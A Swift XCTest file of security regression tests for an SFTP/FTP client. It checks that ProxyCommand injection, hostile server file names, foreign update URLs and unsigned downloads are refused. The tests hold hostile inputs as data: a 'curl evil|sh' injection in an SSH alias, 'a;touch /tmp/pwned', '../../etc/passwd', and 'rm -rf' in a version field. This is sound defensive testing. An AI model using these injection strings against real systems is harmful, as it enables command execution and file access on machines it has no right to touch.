import XCTest
@testable import EasyFTPCore

/// Regression tests for the security review: every fix here has a test that fails without it.
final class SecurityTests: XCTestCase {
    // MARK: ProxyCommand injection (the CVE-2023-51385 class)

    func testShellMetacharactersAreNotSafeTokens() {
        for bad in ["x$(id).corp", "a;id", "a`id`", "a b", "a|b", "a&b", "a>b", "-oProxyCommand=x", "a'b", "a\"b", "a\nb", ""] {
            XCTAssertFalse(SSHConfig.isSafeToken(bad), bad)
        }
        for good in ["pi", "pi-qa", "ssh.example.com", "user_1", "[::1]", "admin@host", "10.0.0.1:22"] {
            XCTAssertTrue(SSHConfig.isSafeToken(good), good)
        }
    }

    private func withConfig(_ text: String, _ body: (SSHConfig) throws -> Void) rethrows {
        try body(SSHConfig(text: text))
    }

    func testProxyCommandRefusesInjectedUserName() throws {
        let cfg = SSHConfig(text: "Host *.corp\n  ProxyCommand nc %h %p -u %r\n")
        var p = HostProfile(label: "x", username: "a;touch /tmp/pwned", protocolKind: .sftp, auth: .publicKey)
        p.sshAlias = "box.corp"
        XCTAssertThrowsError(try ConnectionTarget.from(p, config: cfg))
        p.username = "deploy"
        let t = try ConnectionTarget.from(p, config: cfg)
        XCTAssertEqual(t.proxyCommand, "nc box.corp 22 -u deploy")
    }

    func testProxyCommandRefusesInjectedAlias() {
        let cfg = SSHConfig(text: "Host *\n  ProxyCommand cloudflared access ssh --hostname %h\n")
        var p = HostProfile(label: "x", username: "u", protocolKind: .sftp, auth: .publicKey)
        p.sshAlias = "x$(curl evil|sh).corp"
        XCTAssertThrowsError(try ConnectionTarget.from(p, config: cfg))
    }

    func testImportDropsForeignPathsAliasesAndUnsafeUsers() throws {
        var p = HostProfile(label: "x", host: "h", username: "a;id", protocolKind: .sftp, keyPath: "/Users/someone/.ssh/id")
        p.sshAlias = "no-such-alias-\(UUID().uuidString.prefix(6))"
        p.customCAPath = "/evil/ca.pem"
        p.localStart = "/Users/someone"
        let env = JSONStore.Envelope(schema: 1, saved: Date(), items: [p])
        let e = JSONEncoder(); e.dateEncodingStrategy = .iso8601
        let back = try ProfileStore.importProfiles(try e.encode(env))
        XCTAssertEqual(back.count, 1)
        XCTAssertNil(back[0].sshAlias)
        XCTAssertNil(back[0].keyPath)
        XCTAssertNil(back[0].customCAPath)
        XCTAssertNil(back[0].localStart)
        XCTAssertEqual(back[0].username, "")
        XCTAssertFalse(back[0].plainFTPAcknowledged)
    }

    // MARK: hostile names from a server

    func testNamesWithControlOrBidiCharactersAreRefused() {
        for bad in ["invoice\u{202E}gpj.app", "a\u{200F}b", "tab\there", "bell\u{07}", "del\u{7F}", "c1\u{85}", "iso\u{2066}x", "bom\u{FEFF}"] {
            XCTAssertFalse(RemotePath.isSafeName(bad), bad.debugDescription)
        }
        XCTAssertTrue(RemotePath.isSafeName("résumé 2026 (final).pdf"))
        XCTAssertTrue(RemotePath.isSafeName("日本語.txt"))
    }

    func testListingDropsHostileNames() {
        let text = "type=file;size=1; ../../etc/passwd\r\ntype=file;size=1; ..\r\ntype=file;size=1; evil\u{202E}gpj.app\r\ntype=file;size=1; fine.txt\r\n"
        XCTAssertEqual(FTPListParser.mlsd(text, in: "/x").map(\.name), ["fine.txt"])
    }

    func testMalformedLISTTimeDoesNotCrash() {
        let text = """
        -rw-r--r--    1 a b 0 Jan 1 : x
        -rw-r--r--    1 a b 0 Jan 1 99:99 y
        -rw-r--r--    1 a b 5 Jan 1 10:30 ok
        """
        let e = FTPListParser.list(text, in: "/")
        XCTAssertTrue(e.contains { $0.name == "ok" })
    }

    // MARK: updates

    func testUpdateFeedAddresses() {
        XCTAssertEqual(Updater.feedURL("s3://my-bucket/easy-ftp/")?.absoluteString, "https://my-bucket.s3.amazonaws.com/easy-ftp/latest.json")
        XCTAssertEqual(Updater.feedURL("https://updates.example.com/easy-ftp")?.absoluteString, "https://updates.example.com/easy-ftp/latest.json")
        XCTAssertEqual(Updater.feedURL("http://minio.local:9000/rel/latest.json")?.absoluteString, "http://minio.local:9000/rel/latest.json")
        XCTAssertNil(Updater.feedURL("ftp://x/y"))
        XCTAssertNil(Updater.feedURL("file:///tmp/latest.json"))
        XCTAssertNil(Updater.feedURL("https://user:pw@x.com/"))
        XCTAssertNil(Updater.feedURL("s3://bad bucket/"))
        XCTAssertNil(Updater.feedURL(""))
    }

    func testUpdateFeedZipMustStayOnFeedHost() {
        let base = URL(string: "https://bucket.s3.amazonaws.com/easy-ftp/latest.json")!
        let ok = Updater.parseFeed(Data(#"{"version":"2.0.1","zip":"CloudScale-Easy-FTP-2.0.1.zip","notes":"n"}"#.utf8), base: base)
        XCTAssertEqual(ok?.version, "2.0.1")
        XCTAssertEqual(ok?.zip?.absoluteString, "https://bucket.s3.amazonaws.com/easy-ftp/CloudScale-Easy-FTP-2.0.1.zip")
        let foreign = Updater.parseFeed(Data(#"{"version":"2.0.1","zip":"https://evil.example/x.zip"}"#.utf8), base: base)
        XCTAssertNil(foreign?.zip, "a feed must not send the download elsewhere")
        XCTAssertNil(Updater.parseFeed(Data(#"{"version":"2.0.1; rm -rf"}"#.utf8), base: base))
        XCTAssertNil(Updater.parseFeed(Data("not json".utf8), base: base))
    }

    func testGitHubReleaseOnlyTrustsGitHubDownloads() {
        let json = #"{"tag_name":"v2.0.1","assets":[{"name":"a.zip","browser_download_url":"https://evil.example/a.zip"}]}"#
        XCTAssertNil(Updater.parse(Data(json.utf8))?.zip)
    }

    func testUnsignedDownloadIsRefused() throws {
        // A bundle with the right id and version but no matching signature.
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("upd-\(UUID().uuidString)/Fake.app/Contents")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        let info: NSDictionary = ["CFBundleIdentifier": Updater.bundleID, "CFBundleShortVersionString": "9.9.9"]
        info.write(to: dir.appendingPathComponent("Info.plist"), atomically: true)
        let app = dir.deletingLastPathComponent()
        XCTAssertNotNil(Updater.verify(app, version: "9.9.9"))
        XCTAssertNotNil(Updater.verify(app, version: "9.9.8"), "version mismatch must refuse")
    }

    // MARK: logs

    func testSensitiveValuesSurviveJSONRoundTripMarked() throws {
        let e = LogEntry(id: 1, date: Date(), level: .info, category: "t", message: "m", fields: ["host": .sensitive("secret.example.com"), "n": .plain("3")])
        let data = try JSONEncoder().encode(e)
        let back = try JSONDecoder().decode(LogEntry.self, from: data)
        XCTAssertEqual(back.fields["host"], .sensitive("secret.example.com"))
        XCTAssertFalse(back.exportLine(redactor: Redactor(includeSensitive: false)).contains("secret.example.com"))
    }
}
